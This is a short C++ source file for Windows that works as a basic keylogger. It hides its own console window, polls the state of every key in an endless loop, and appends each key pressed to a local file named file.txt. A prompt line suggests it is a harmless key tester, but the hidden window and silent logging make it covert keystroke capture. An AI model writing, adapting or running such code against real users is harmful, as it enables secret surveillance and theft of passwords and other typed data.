#include <windows.h>
#include <iostream>
#include <conio.h>
#include <fstream>


using namespace std;

int main(){
ShowWindow(GetConsoleWindow(), SW_HIDE);

ofstream file("file.txt",std::ios::app);
if(!file.is_open()){
cerr<<"Error opening the file"<<endl;
return 1;
}
cout<<"Please enter your keys to know which are they" << endl;

while(true){
for (int i=0;i<256;++i){

if (i == VK_ESCAPE && (GetAsyncKeyState(i) & 0x8000)){
system("cls");
continue;
}

if(GetAsyncKeyState(i)& 0x8000){

char keychar=static_cast<char>(i);
cout<< "Pressed key:" <<keychar<<endl;
file<<keychar;
file.flush();

}

}
Sleep(70);

}
file.close();
return 0;
}
